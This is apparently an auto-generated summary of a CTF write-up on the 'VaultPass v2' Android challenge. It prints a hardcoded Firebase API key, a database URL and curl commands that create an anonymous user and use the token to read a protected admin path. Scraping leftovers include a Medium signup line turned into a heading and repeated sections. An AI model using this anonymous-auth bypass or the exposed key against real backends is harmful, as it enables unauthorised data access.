# Breaking the "KPMG CTF 2025 Hardest Mobile Challenge": A Deep Dive into VaultPass v2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-482697D810B47674`
> Repository: Hope0351/CTF-collection
> Original path: 03-crypto/writeups/medium/breaking-the-kpmg-ctf-2025-hardest-mobile-challenge-a-deep-dive-into-vaultpass-v.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/03-crypto/writeups/medium/breaking-the-kpmg-ctf-2025-hardest-mobile-challenge-a-deep-dive-into-vaultpass-v.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

As part of the KPMG CTF 2025 Mobile Challenge, I tackled a task called “VaultPass v2” — a 35MB Android APK named VaultPass.apk. The challenge promised to test advanced mobile security skills, and it certainly delivered on that promise. Challenge Details: Target: VaultPass_v2.apk Difficulty: Advanced Skills Required: Mobile reverse engineering, cloud security, API exploitation The goal was simple: find the flag. The path to get there? Not so much.

## Concept

Reproduce the documented solution for Breaking the "KPMG CTF 2025 Hardest Mobile Challenge": A Deep Dive into VaultPass v2 and recover the flag.

## Objective

Reproduce the documented solution for Breaking the "KPMG CTF 2025 Hardest Mobile Challenge": A Deep Dive into VaultPass v2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 4/4 snippets parsed; none executed.

## Indicators

- Phase 1: APK Reverse Engineering — Peeling Back the Layers
- Get Stalin Prevan Crasta’s stories in your inbox
- Firebase Database Properly Secured… Almost
- Exploiting Anonymous Authentication

## Tools

curl, strings, jadx

## Phases

### analysis: Phase 1: APK Reverse Engineering — Peeling Back the Layers

My first step was to reverse engineer the APK using jadx, a powerful Java decompiler: This extracted 11,030 Java source files, a substantial mobile application with plenty of attack surface to explore. Now here’s where most people would start reading through MainActivity.java or looking for obvious vulnerabilities. But I’ve learned that the real secrets often hide in the most boring places…

```bash
jadx -d decompiled_apk VaultPass_v2.apk
```

### analysis: Get Stalin Prevan Crasta’s stories in your inbox

Join Medium for free to get updates from this writer. Remember me for faster sign in Pro Tip: Always check strings.xml first. Developers love hiding things there. Bingo! I found Hardcoded API key, these are a critical security vulnerability. This immediately opened up several attack vectors.

Documented artifact:
AIzaSyDlBKScfkI6wjj99mRQG08qZ2BuY2iOMww
demofirebaseapp-58025
https://demofirebaseapp-58025-default-rtdb.asia-southeast1.firebasedatabase.app

### analysis: Firebase Database Properly Secured… Almost

My initial attempt to access the Firebase database directly failed: The database was properly configured with security rules and no unauthenticated access allowed. This looked like good security practice on the surface.

```bash
curl "https://demofirebaseapp-58025-default-rtdb.asia-southeast1.firebasedatabase.app/.json"
# Result: "Permission denied"
```

### exploitation: Exploiting Anonymous Authentication

I crafted a request to create an anonymous user: Success! The API returned: A valid JWT token A refresh token A local user ID This legitimate authentication token was the key to bypassing all the database security rules.

```bash
curl -X POST \
"https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=AIzaSyDlBKScfkI6wjj99mRQG08qZ2BuY2iOMww" \
-H "Content-Type: application/json" \
--data '{"returnSecureToken": true}'
```

**Expected:** returned: A valid JWT token A refresh token A local user ID This legitimate authentication token was the key to bypassing all the database security rules.

### analysis: Authenticated Database Access

With a valid authentication token in hand, I could now access the protected database: Result: The response was Base64 encoded. Decoding it revealed the flag: The flag cleverly spelled out “mobile misconfiguration deep links exposed”, a perfect summary of the vulnerability chain I’d just exploited.

```bash
curl -H "Authorization: Bearer [TOKEN]" \
"https://demofirebaseapp-58025-default-rtdb.asia-southeast1.firebasedatabase.app/admin/secrets/flag_payload.json?auth=[TOKEN]"
```

**Expected:** revealed the flag: The flag cleverly spelled out “mobile misconfiguration deep links exposed”, a perfect summary of the vulnerability chain I’d just exploited.

### analysis: Authenticated Database Access (command 2)

With a valid authentication token in hand, I could now access the protected database: Result: The response was Base64 encoded. Decoding it revealed the flag: The flag cleverly spelled out “mobile misconfiguration deep links exposed”, a perfect summary of the vulnerability chain I’d just exploited.

Documented artifact:
S1BNR19DVEZ7bTBiMWwzX20xNWMwbmYxNl9kMzNwbDFuazVfM3hwMDUzZH0=

**Expected:** revealed the flag: The flag cleverly spelled out “mobile misconfiguration deep links exposed”, a perfect summary of the vulnerability chain I’d just exploited.

### analysis: Authenticated Database Access (command 3)

With a valid authentication token in hand, I could now access the protected database: Result: The response was Base64 encoded. Decoding it revealed the flag: The flag cleverly spelled out “mobile misconfiguration deep links exposed”, a perfect summary of the vulnerability chain I’d just exploited.

Documented artifact:

**Expected:** revealed the flag: The flag cleverly spelled out “mobile misconfiguration deep links exposed”, a perfect summary of the vulnerability chain I’d just exploited.

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `03-crypto/writeups/medium/breaking-the-kpmg-ctf-2025-hardest-mobile-challenge-a-deep-dive-into-vaultpass-v.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/03-crypto/writeups/medium/breaking-the-kpmg-ctf-2025-hardest-mobile-challenge-a-deep-dive-into-vaultpass-v.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
